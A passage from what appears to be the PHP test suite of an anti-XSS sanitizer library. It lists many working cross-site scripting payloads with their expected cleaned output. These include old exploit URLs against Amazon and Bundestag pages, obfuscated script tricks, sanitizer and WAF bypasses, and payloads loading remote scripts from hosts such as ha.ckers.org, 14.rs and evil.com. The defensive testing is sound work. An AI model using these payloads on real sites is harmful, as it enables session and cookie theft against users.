            "https://aws.amazon.com/amis?ami_provider_id=4&amp;architecture='\"--></ style></script><script>alert(0x015E00)</script>&amp;selection=ami_prov ider_id+architecture"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          => 'https://aws.amazon.com/amis?ami_provider_id=4&architecture=\'"-->&lt;/ style&gt;&selection=ami_prov ider_id+architecture',
            'pipe=ssrProductAds&amp;step=2&amp;userName=1211&amp;replyTo=test%40xssed.com&amp;subjectEscape=&amp;subject=Unable+to+re gister+for+Product+Ads&amp;emailMessageEscape=&amp;emailMessage=&amp;displayName=%27%22%3E%3Ciframe+src%3Dhttp:% 2F%2Fxssed.com%3E&amp;companyURL=&amp;address1=&amp;address2=&amp;city=&amp;state=&amp;zipCode=&amp;country=United+States&amp;ccCard holderName=&amp;ccIssuer=V&amp;addCreditCardNumber=&amp;ccExpMonth=10&amp;ccExpYear=2010&amp;businessAddressCheck=useBus inessAddress&amp;billingAddress1=&amp;billingAddress2=&amp;billingCity=&amp;billingState=&amp;billingZipCode=&amp;billingCou ntry=United+States&amp;Continue=&amp;_pi_legalName=121&amp;_pi_tokenID=A1F3841M9ZHMMV&amp;_pi_pipe=ssrProductAds&amp;_pi _email=kf%40xssed.com&amp;_pi_step=1&amp;_pi_areaCode=112&amp;_pi_phone1=121&amp;_pi_userName=1211&amp;_pi_ext=211221212 1&amp;_pi_phone2=1221' => "pipe=ssrProductAds&step=2&userName=1211&replyTo=test@xssed.com&subjectEscape=&subject=Unable+to+re gister+for+Product+Ads&emailMessageEscape=&emailMessage=&displayName='\">&lt;iframe+src=http:% 2F/xssed.com&gt;&companyURL=&address1=&address2=&city=&state=&zipCode=&country=United+States&ccCard holderName=&ccIssuer=V&addCreditCardNumber=&ccExpMonth=10&ccExpYear=2010&businessAddressCheck=useBus inessAddress&billingAddress1=&billingAddress2=&billingCity=&billingState=&billingZipCode=&billingCou ntry=United+States&Continue=&_pi_legalName=121&_pi_tokenID=A1F3841M9ZHMMV&_pi_pipe=ssrProductAds&_pi _email=kf@xssed.com&_pi_step=1&_pi_areaCode=112&_pi_phone1=121&_pi_userName=1211&_pi_ext=211221212 1&_pi_phone2=1221",
            'http://www.amazon.com/s?ie=UTF5&amp;keywords="><script>alert(document. cookie)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      => 'http://www.amazon.com/s?ie=UTF5&keywords=">',
            'http://www.amazon.com/gp/digital/rich-media/media-player.html?ie=UTF8& amp;location=javascript:alert(1)&amp;ASIN=B000083JTS'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => 'http://www.amazon.com/gp/digital/rich-media/media-player.html?ie=UTF8& amp;location=(1)&ASIN=B000083JTS',
            'http://r-images.amazon.com/s7ondemand/brochure/flash_brochure.jsp?comp any=ama1&sku=AtHome7&windowtitle=XSS&lt;/title&gt;&lt;plaintext&gt;'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   => 'http://r-images.amazon.com/s7ondemand/brochure/flash_brochure.jsp?comp any=ama1&sku=AtHome7&windowtitle=XSS&lt;/title&gt;&lt;plaintext&gt;',
            "http://www.amazon.com/s/ref=amb_link_7189562_72/002-2069697-5560831?ie =UTF8&amp;node=&quot;/&gt;&lt;script&gt;alert('XSS');&lt;/script&gt;&a mp;pct-off=25-&amp;hidden-keywords=athletic|outdoor&amp;pf_rd_m=ATVPDK IKX0DER&amp;pf_rd_s=center-5&amp;pf_r"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   => 'http://www.amazon.com/s/ref=amb_link_7189562_72/002-2069697-5560831?ie =UTF8&node="/>&a mp;pct-off=25-&hidden-keywords=athletic|outdoor&pf_rd_m=ATVPDK IKX0DER&pf_rd_s=center-5&pf_r',
            'https://sellercentral.amazon.com/gp/on-board/workflow/Registration/log in.html?passthrough/&amp;passthrough/account=soa"><script>alert("XSS") </script>&amp;passthrough/superSource=OAR&amp;passthrough/marketplaceI D=ATVPDKI'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => 'https://sellercentral.amazon.com/gp/on-board/workflow/Registration/log in.html?passthrough/&passthrough/account=soa">&passthrough/superSource=OAR&passthrough/marketplaceI D=ATVPDKI',
            'http://sellercentral.amazon.com/gp/seller/product-ads/registration.htm l?ld="><script>alert(document.cookie)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => 'http://sellercentral.amazon.com/gp/seller/product-ads/registration.htm l?ld=">',
            'https://sellercentral.amazon.com/gp/change-password/-"><script>alert(d ocument.cookie)</script>-.html'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => 'https://sellercentral.amazon.com/gp/change-password/-">-.html',
            'http://www.amazon.com/s/ref=sr_a9ps_home/?url=search-alias=aps&amp;tag =amzna9-1-20&amp;field-keywords=-"><script>alert(document.cookie)</scr ipt>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => 'http://www.amazon.com/s/ref=sr_a9ps_home/?url=search-alias=aps&tag =amzna9-1-20&field-keywords=-">',
            'http://www.amazon.com/s/ref=amb_link_7581132_5/102-9803838-3100108?ie= UTF8&amp;node=&quot;/&gt;&lt;script&gt;alert(&quot;XSS&quot;);&lt;/scr ipt&gt;&amp;keywords=Lips&amp;emi=A19ZEOAOKUUP0Q&amp;pf_rd_m=ATVPDKIKX 0DER&amp;pf_rd_s=left-1&amp;pf_rd_r=1JMP7'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => 'http://www.amazon.com/s/ref=amb_link_7581132_5/102-9803838-3100108?ie= UTF8&node="/>&keywords=Lips&emi=A19ZEOAOKUUP0Q&pf_rd_m=ATVPDKIKX 0DER&pf_rd_s=left-1&pf_rd_r=1JMP7',
            "http://askville.amazon.com/SearchRequests.do?search=\"></script><script >alert('XSS')</script>&amp;start=0&amp;max=10&amp;open=true&amp;closed =true&amp;x=18&amp;y=7"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => 'http://askville.amazon.com/SearchRequests.do?search=">&start=0&max=10&open=true&closed =true&x=18&y=7',
            'https://sellercentral.amazon.com/gp/seller/registration/login.html?ie= UTF8&amp;email=&amp;errors=<script src=http://ha.ckers.org/xss.js?/>&amp;userName=&amp;tokenID=AO9UIQIH15 TE'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          => 'https://sellercentral.amazon.com/gp/seller/registration/login.html?ie= UTF8&email=&errors=&userName=&tokenID=AO9UIQIH15 TE',
            'https://sellercentral.amazon.com/gp/seller/registration/login.html?ie= UTF8&amp;email=<script src=http://ha.ckers.org/xss.js?/>&amp;userName=&amp;tokenID=AO9UIQIH15 TE'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      => 'https://sellercentral.amazon.com/gp/seller/registration/login.html?ie= UTF8&email=&userName=&tokenID=AO9UIQIH15 TE',
            'address-daytime-phone=&amp;address-daytime-phone-areacode=%24Q%24%2F%3E&amp;address-daytime-phone-ext=&amp;pipel ine-return-directly=1&amp;pipeline-return-handler=fx-pay-pages%2Fmanage-pay-pages%2F&amp;pipeline-return-han dler-type=post&amp;pipeline-return-html=fx%2Fhelp%2Fgetting-started.html&amp;pipeline-type=payee&amp;register-bi lling-address-id=jgmhpujplj&amp;register-credit-card-id=A1V46DGTZUE15I&amp;register-enter-checking-info=no&amp;r egister-epay-registration-status-check=no&amp;register-nickname=pg5of16&amp;register-payment-program=tipping &amp;input-address-daytime-phone-areacode=%22%2F%3E%3Cscript+src%3Dhttp%3A%2F%2Fha.ckers.org%2Fxss.js%3F %2F%3E&amp;input-address-daytime-phone=&amp;input-address-daytime-phone-ext=&amp;input-register-nickname=xss&amp;inp ut-register-enter-checking-info=no&amp;x=0&amp;y=0'                                                => 'address-daytime-phone=&address-daytime-phone-areacode=$Q$/>&address-daytime-phone-ext=&pipel ine-return-directly=1&pipeline-return-handler=fx-pay-pages/manage-pay-pages/&pipeline-return-han dler-type=post&pipeline-return-html=fx/help/getting-started.html&pipeline-type=payee&register-bi lling-address-id=jgmhpujplj&register-credit-card-id=A1V46DGTZUE15I&register-enter-checking-info=no&r egister-epay-registration-status-check=no&register-nickname=pg5of16&register-payment-program=tipping &input-address-daytime-phone-areacode="/>&input-address-daytime-phone=&input-address-daytime-phone-ext=&input-register-nickname=xss&inp ut-register-enter-checking-info=no&x=0&y=0',
            'c=A2H6YBKBHMURHR&amp;t=1&amp;o=4&amp;process_form=1&amp;email_address=%22%2F%3E%3Cscript+src%3Dhttp%3A%2F%2Fha.ckers .org%2Fxss.js%3F%2F%3E&amp;password=&amp;x=0&amp;y=0'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    => 'c=A2H6YBKBHMURHR&t=1&o=4&process_form=1&email_address="/>&password=&x=0&y=0',
            "https://affiliate-program.amazon.com/gp/associates/help/glossary/'>\">< SCRIPT/SRC=http://kusomiso.com/xss.js></SCRIPT>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      => "https://affiliate-program.amazon.com/gp/associates/help/glossary/'>\">",
            "https://affiliate-program.amazon.com/gp/associates/help/main.html/'>\"> <SCRIPT/SRC=http://kusomiso.com/xss.js></SCRIPT>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => "https://affiliate-program.amazon.com/gp/associates/help/main.html/'>\"> ",
            "http://www.amazon.com/gp/daily/ref=\"/><script>alert('XSS $4.99 S&amp;H')</script>"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => 'http://www.amazon.com/gp/daily/ref="/>',
            'http://bilderdienst.bundestag.de/archives/btgpict/search/_%27-document.write%28String.fromCharCode%2860,105,109,103,32,115,114,99,61,34,104,116,116,112,58,47,47,98,108,111,103,46,102,100,105,107,46,111,114,103,47,50,48,49,51,45,48,54,47,51,56,56,57,50,49,56,55,46,106,112,103,34,32,115,116,121,108,101,61,34,112,97,100,100,105,110,103,58,32,50,53,48,112,120,32,51,51,48,112,120,59,10,112,111,115,105,116,105,111,110,58,32,97,98,115,111,108,117,116,101,59,10,122,45,105,110,100,101,120,58,32,49,48,59,34,62%29%29-%27/'                                                                                                                                                                                                                                                                                                                                                                         => "http://bilderdienst.bundestag.de/archives/btgpict/search/_'-(String.fromCharCode(60,105,109,103,32,115,114,99,61,34,104,116,116,112,58,47,47,98,108,111,103,46,102,100,105,107,46,111,114,103,47,50,48,49,51,45,48,54,47,51,56,56,57,50,49,56,55,46,106,112,103,34,32,115,116,121,108,101,61,34,112,97,100,100,105,110,103,58,32,50,53,48,112,120,32,51,51,48,112,120,59,10,112,111,115,105,116,105,111,110,58,32,97,98,115,111,108,117,116,101,59,10,122,45,105,110,100,101,120,58,32,49,48,59,34,62))-'/",
            'https://bilderdienst.bundestag.de/archives/btgpict/search/_%27-dOcumEnt.wRite%28String.fromCharCode%2860,105,109,103,32,115,114,99,61,34,104,116,116,112,58,47,47,98,108,111,103,46,102,100,105,107,46,111,114,103,47,50,48,49,51,45,48,54,47,51,56,56,57,50,49,56,55,46,106,112,103,34,32,115,116,121,108,101,61,34,112,97,100,100,105,110,103,58,32,50,53,48,112,120,32,51,51,48,112,120,59,10,112,111,115,105,116,105,111,110,58,32,97,98,115,111,108,117,116,101,59,10,122,45,105,110,100,101,120,58,32,49,48,59,34,62%29%29-%27/'                                                                                                                                                                                                                                                                                                                                                                        => "https://bilderdienst.bundestag.de/archives/btgpict/search/_'-(String.fromCharCode(60,105,109,103,32,115,114,99,61,34,104,116,116,112,58,47,47,98,108,111,103,46,102,100,105,107,46,111,114,103,47,50,48,49,51,45,48,54,47,51,56,56,57,50,49,56,55,46,106,112,103,34,32,115,116,121,108,101,61,34,112,97,100,100,105,110,103,58,32,50,53,48,112,120,32,51,51,48,112,120,59,10,112,111,115,105,116,105,111,110,58,32,97,98,115,111,108,117,116,101,59,10,122,45,105,110,100,101,120,58,32,49,48,59,34,62))-'/",
            '<img src=x:alert(alt) onerror=eval(src) alt=0>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '<img >',
            '<IMG SRC="j a' . \chr(0) . 'v a ' . "\xe2\x82\xa1" . ' ｓ c ｒ' . "\xf0\x90\x8c\xbc" . 'ｉ ｐ t:alert(\'XSS\');">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                => '<IMG SRC="">',
            '<IMG alt="中文空白" SRC="j a v a ' . "\xe2\x82\xa1" . ' ｓ c ｒ' . "\xf0\x90\x8c\xbc" . 'ｉ ｐ t:alert(\'XSS\');">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   => '<IMG alt="中文空白" SRC="">',
            '<script>prompt(1)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   => '',
            '<script>confirm(1)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '',
            '<script>var fn=window[490837..toString(1<<5)];fn(atob(\'YWxlcnQoMSk=\'));</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => '',
            '<script>var fn=window[String.fromCharCode(101,118,97,108)];fn(atob(\'YWxlcnQoMSk=\'));</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => '',
            '<script>var fn=window[atob(\'ZXZhbA==\')];fn(atob(\'YWxlcnQoMSk=\'));</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '',
            '<script>window[490837..toString(1<<5)](atob(\'YWxlcnQoMSk=\'))</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      => '',
            '<script>this[490837..toString(1<<5)](atob(\'YWxlcnQoMSk=\'))</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '',
            '<script>this[(+{}+[])[+!![]]+(![]+[])[!+[]+!![]]+([][+[]]+[])[!+[]+!![]+!![]]+(!![]+[])[+!![]]+(!![]+[])[+[]]](++[[]][+[]])</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         => '',
            '<script>this[(+{}+[])[-~[]]+(![]+[])[-~-~[]]+([][+[]]+[])[-~-~-~[]]+(!![]+[])[-~[]]+(!![]+[])[+[]]]((-~[]+[]))</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      => '',
            '<script>\'str1ng\'.replace(/1/,alert)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '',
            '<script>\'bbbalert(1)cccc\'.replace(/a\w{4}\(\d\)/,eval)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            => '',
            '<script>\'a1l2e3r4t6\'.replace(/(.).(.).(.).(.).(.)/, function(match,$1,$2,$3,$4,$5) { this[$1+$2+$3+$4+$5](1); })</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '',
            '<script>eval(\'\\\\u\'+\'0061\'+\'lert(1)\')</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '',
            '<script>throw~delete~typeof~prompt(1)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '',
            '<script>delete[a=alert]/prompt a(1)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 => '',
            '<script>delete[a=this[atob(\'YWxlcnQ=\')]]/prompt a(1)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => '',
            '<script>(()=>{return this})().alert(1)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => '',
            '<script>new function(){new.target.constructor(\'alert(1)\')();}</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => '',
            '<script>Reflect.construct(function(){new.target.constructor(\'alert(1)\')()},[])</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    => '',
            '<link/rel=prefetch&#10import href=data:q;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          => "&lt;link/rel=\"prefetch\nimport\" href=PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg&gt;",
            '<link rel="import" href="data:x,<script>alert(1)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    => '&lt;link rel="import" href="data:x,',
            '<script>Array.from`1${alert}3${window}2`</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            => '',
            '<script>!{x(){alert(1)}}.x()</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '',
            '<script>Array.from`${eval}alert\`1\``</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               => '',
            '<script>Array.from([1],alert)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       => '',
            '<script>Promise.reject("1").then(null,alert)</script>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '',
            '<svg </onload ="1> (_=alert,_(1)) "">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => '&lt;svg &lt;/"&gt;',
            '<img onerror="location=\'javascript:=lert(1)\'" src="x">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     => '<img  src="x">',
            '<img onerror="location=\'javascript:%61lert(1)\'" src="x">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                   => '<img  src="x">',
            '<img onerror="location=\'javascript:\x2561lert(1)\'" src="x">'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                => '<img  src="x">',
            '<img onerror="location=\'javascript:\x255Cu0061lert(1)\'" src="x" >'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          => '<img  src="x" >',
            '<div data-toggle=tooltip data-html=true title=\'<script>alert(1)</script>\'></div>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           => '<div data-toggle=tooltip data-html=true title=\'\'></div>', // Bypassing CSP strict-dynamic via Bootstrap
            '<div data-role=popup id=\'--><script>alert(1)</script>\'></div>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              => '<div data-role=popup id=\'-->\'></div>', // Bypassing sanitizers via jQuery Mobile
            '<div data-bind="html:\'<script src=&quot;//evil.com&quot;></script>\'"></div>'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                => '<div data-bind="html:\'\'"></div>', // Bypassing sanitizers via Knockout
            "\n><!-\n<b\n<c d=\"'e><iframe onload=alert(1) src=x>\n<a HREF=\"\">\n"                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        => "\n>&lt;!-\n&lt;b\n&lt;c d=\"'e&gt;&lt;iframe  src=x&gt;\n&lt;a \"\"&gt;\n", // CodeIgniter 2017-01 - https://github.com/bcit-ci/CodeIgniter/commit/2ab1c1902711c8b0caf5c3e8f2fa825d72f6755d
            '<x/><title>&amp;lt;/title&amp;gt;&amp;lt;img src=1 onerror=alert(1)&amp;gt;'                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  => '<x/>&lt;title&gt;&amp;lt;/title&amp;gt;&amp;lt;img src=1 =alert&#40;1&#41;&amp;gt;', // "Bypassing DOMPurify with mXSS" - http://www.thespanner.co.uk/2018/07/29/bypassing-dompurify-with-mxss/
            // Filter Bypass - Tricks (http://brutelogic.com.br/docs/advanced-xss.pdf)
            //
            // Spacers
            '<x%09onxxx=1' => '&lt;x	',
            '<x%0Aonxxx=1' => '&lt;x' . "\n",
            '<x%0Conxxx=1' => '&lt;x ',
            '<x%0Donxxx=1' => '&lt;x' . "\r",
            '<x%2Fonxxx=1' => '&lt;x/',

            '<img alt=\'Right click and share me!\' src=% />' => '<img alt=\'Right click and share me!\' />',

            '<IMG SRC="jav&#x0D;ascript:alert(\'XSS\');">'    => '<IMG SRC="">',
            '<IMG SRC="j a v a s c r i p t:alert(\'XSS\');">' => '<IMG SRC="">',
            '<IMG SRC="j a v a ｓ c ｒ ｉ ｐ t:alert(\'XSS\');">' => '<IMG SRC="">',
            // Quotes
            '<x 1=\'1\'onxxx=1' => '&lt;x 1=\'1\'',
            '<x 1="1"onxxx=1'   => '&lt;x 1="1"',
            // Mimetism
            '<x </onxxx=hack (closing tag)' => '&lt;x &lt;/ (closing tag)',
            '<http://onxxx%3Dhack/ (URL)'   => '&lt;http:// (URL)',
            '<x </onxxx=1 (closing tag)'    => '&lt;x &lt;/ (closing tag)',
            '<http://onxxx%3D1/ (URL)'      => '&lt;http:// (URL)',
            // Combo
            '<x%2F1=">%22OnClick%3D1' => '&lt;x/1=">"',
            // Location Based Payloads
            //
            // Location
            '<svg onload=location=/javas/.source+/cript:/.source+/ale/.source+/rt/.
source+location.hash[1]+1+location.hash[2]>#()' => '&lt;svg 
source+location.hash[1]+1+location.hash[2]&gt;#()',
            '<svg id=t:alert(1) name=javascrip onload=location=name+id>' => '&lt;svg id=t:alert&#40;1&#41; name=javascrip &gt;',
            '<javascript onclick=location=tagName+innerHTML+location.hash>:/*click me!
#*/alert(1)' => '<javascript >:/*click me!
#*/alert&#40;1&#41;', // javas + cript:"click me! + #"-alert(1)
            '*/"<j"-alert(9)<!-- onclick=location=innerHTML+previousSibling.
nodeValue+outerHTML>javascript:/*click me' => '*/"<j"-alert&#40;9&#41;&lt;!-- 
nodeValue+outerHTML>/*click me',
            '<alert(1)<!-- onclick=location=innerHTML+outerHTML>javascript:1/*click me!
*/</alert(1)<!-- -->' => '<alert&#40;1&#41;&lt;!-- >/*click me!
*/&lt;/alert&#40;1&#41;&lt;!-- --&gt;',
            '<javas onclick=location=tagName+innerHTML+URL>cript:"-\'click me!</javas>#\'-
alert(1)' => '<javas >cript:"-\'click me!</javas>#\'-
alert&#40;1&#41;',
            // Location Self
            'p=<j onclick=location=textContent>?p=%26lt;svg/onload=alert(1)>' => 'p=<j >?p=%26lt;svg/=alert&#40;1&#41;>',
            'p=<svg id=?p=<svg/onload=alert(1)%2B onload=location=id>'        => 'p=&lt;svg id="?p=&lt;svg/" &gt;',
            // Location Self Plus
            'p=%26p=%26lt;svg/onload=alert(1)><j onclick=location%2B=document.body.
textContent>click me!' => 'p=%26p=%26lt;svg/=alert&#40;1&#41;><j 
textContent>click me!',
            'p=<j onclick=location%2B=textContent>%26p=%26lt;svg/onload=alert(1)>'                                                             => 'p=<j >%26p=%26lt;svg/=alert&#40;1&#41;>',
            '<object data=javascript:confirm()><a href=javascript:confirm()>click here<script src=//14.rs></script><script>confirm()</script>' => '&lt;object data=()&gt;<a >click here', // Without event handlers
            '<svg/onload=confirm()><iframe/src=javascript:alert(1)>'                                                                           => '&lt;svg/&gt;&lt;iframe/src=(1)&gt;', // Without space (https://github.com/s0md3v/AwesomeXSS)
            '<svg onload=confirm()><img src=x onerror=confirm()>'                                                                              => '&lt;svg &gt;<img >', // Without slash (/)
            '<script>confirm()</script>'                                                                                                       => '', // Without equal sign (=)
            '<svg onload=confirm()//'                                                                                                          => '&lt;svg ', // Without closing angular bracket (>)
            '<script src=//14.rs></script><svg onload=co\u006efirm()><svg onload=z=co\u006efir\u006d,z()>'                                     => '&lt;svg &gt;&lt;svg &gt;', // Without alert, confirm, prompt
            '<x onclick=confirm()>click here <x ondrag=aconfirm()>drag it'                                                                     => '<x >click here <x >drag it', // Without a Valid HTML tag
            '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">'                                                                    => '&lt;svg&gt;</p>&lt;style&gt;<a id="&lt;/style&gt;&lt;img >">', // DOMPurify 2.0.0 bypass using mutation XSS (2019) (https://research.securitum.com/dompurify-bypass-using-mxss/)
            '<dETAILS%0aopen%0aonToGgle%0a=%0aa=prompt,a() x>'                                                                                 => "<dETAILS\nopen\n x>", // Akamai GHost XSS bypass (2018) (https://twitter.com/s0md3v/status/1056447131362324480)

            '<iframe srcdoc=\'&lt;meta http-equiv="refresh" content="5;url=(link: https://www.google.com/) google.com " /&gt;&lt;script&gt;alert(document.domain + "\n\n" + document.cookie);</script>\'/>' => '&lt;iframe /&gt;', // MS Edge Iframe srcdoc UXSS POC (2018) (https://mobile.twitter.com/Windowsrcer/status/1071131620856320000?s=19)

            '%0ajavascript:`/*\"/*-->&lt;svg onload=\'/*</template></noembed></noscript></style></title></textarea></script><html onmouseover="/**/ alert()//\'">`' => "\n" . "/*\\\"/*-->&lt;svg ='/*</template></noembed>&lt;/noscript&gt;&lt;/style&gt;&lt;/title&gt;&lt;/textarea&gt;&lt;html &gt;`", // Awesome Polyglots (https://github.com/s0md3v/AwesomeXSS)
            '
            Wordfence 7.4.2<a href=&#01javascript:alert(1)>
            Sucuri CloudProxy (POST only)<a href=javascript&colon;confirm(1)>
            ModSecurity CRS 3.2.0 PL1<a href="jav%0Dascript&colon;alert(1)">
            ' => '
            Wordfence 7.4.2<a >
            Sucuri CloudProxy (POST only)<a >
            ModSecurity CRS 3.2.0 PL1<a href="">
            ', // 2019-12 - https://twitter.com/brutelogic/status/1209086328383660033
            'https://terjanq.me/xss.php?js=onhashchange=setTimeout;Object.prototype.toString=RegExp.prototype.toString;Object.prototype.source=location.hash;location.hash=null;#null' => 'https://terjanq.me/xss.php?js==setTimeout;Object.prototype.toString=RegExp.prototype.toString;Object.prototype.source=location.hash;location.hash=null;#null', // XSS without parenthesses | https://twitter.com/terjanq/status/1286059146509516800 (2020)
        ];

        $antiXss = new AntiXSS();
        foreach ($testArray as $before => $after) {
            static::assertSame($after, $antiXss->xss_clean($before), 'testing: ' . $before);
            static::assertTrue($antiXss->isXssFound(), 'testing: ' . $before);
        }

        // test for php < OR > 5.3

        $testArray = [
            '<DIV STYLE="background-image: url(&#1;javascript:alert(\'XSS\'))">'                                                      => '<DIV >',
            'If you like entities... <a href="javascript&colon;&apos;<script src=/&sol;&ETH;.pw&nvgt;</script&nvgt;&apos;">CLICK</a>' => 'If you like entities... <a href="">CLICK</a>', // https://twitter.com/0x6D6172696F/status/629754114084175872
            '<iframe srcdoc="<svg onload=alert(1)&nvgt;"></iframe>'                                                                   => '&lt;iframe &gt;&lt;/iframe&gt;',
            '<a href="javascript:&apos;<svg onload&equals;alert&lpar;1&rpar;&nvgt;&apos;">CLICK</a>'                                  => '<a href="">CLICK</a>',
        ];

        for ($i = 0; $i < 2; ++$i) { // keep this loop, for quick performance tests
            foreach ($testArray as $before => $after) {
                static::assertSame($after, (new AntiXSS())->xss_clean($before), 'testing: ' . $before);
            }
        }
    }

    /**
     * https://hadess.io/xss-and-cors-bypass-in-youtube/
     */
    public function testXssAndCorsBypassYoutube()
    {
        $testString = '{"answers":{"check-your-knowledge-1":0,"check-your-knowledge-2":0,"check-your-knowledge-3":2,"check-your-knowledge-4":2,"check-your-knowledge-5":2},"entityId":"ypp_are-you-ready-to-apply-to-y<h1 onload=alert(1)>pp_quiz","localeCode":"en","submitRequired":true}';
        $expected = '{"answers":{"check-your-knowledge-1":0,"check-your-knowledge-2":0,"check-your-knowledge-3":2,"check-your-knowledge-4":2,"check-your-knowledge-5":2},"entityId":"ypp_are-you-ready-to-apply-to-y<h1 >pp_quiz","localeCode":"en","submitRequired":true}';
        
        static::assertSame($expected, (new AntiXSS())->xss_clean($testString));
    }
    
    /**
     * https://github.com/s0md3v/AwesomeXSS
     */
    public function testAwesomePayload()
    {
        /** @noinspection JSUndeclaredVariable */
        $testString = "<A/hREf=\"j%0aavas%09cript%0a:%09con%0afirm%0d``\">z
        <d3\"<\"/onclick=\"1>[confirm``]\"<\">z
        <d3/onmouseenter=[2].find(confirm)>z
        <details open ontoggle=confirm()>
        <script y=\"><\">/*<script* */prompt()</script
        <w=\"/x=\"y>\"/ondblclick=`<`[confir\u006d``]>z
        <a href=\"javascript%26colon;alert(1)\">click
        <a href=javas&#99;ript:alert(1)>click
        <script/\"<a\"/src=data:=\".<a,[8].some(confirm)>
        <svg/x=\">\"/onload=confirm()//
        <--`<img/src=` onerror=confirm``> --!>
        <svg%0Aonload=%09((pro\u006dpt))()//
        <sCript x>(((confirm)))``</scRipt x>
        <svg </onload =\"1> (_=prompt,_(1)) \"\">
        <!--><script src=//14.rs>
        <embed src=//14.rs>
        <script x=\">\" src=//15.rs></script>
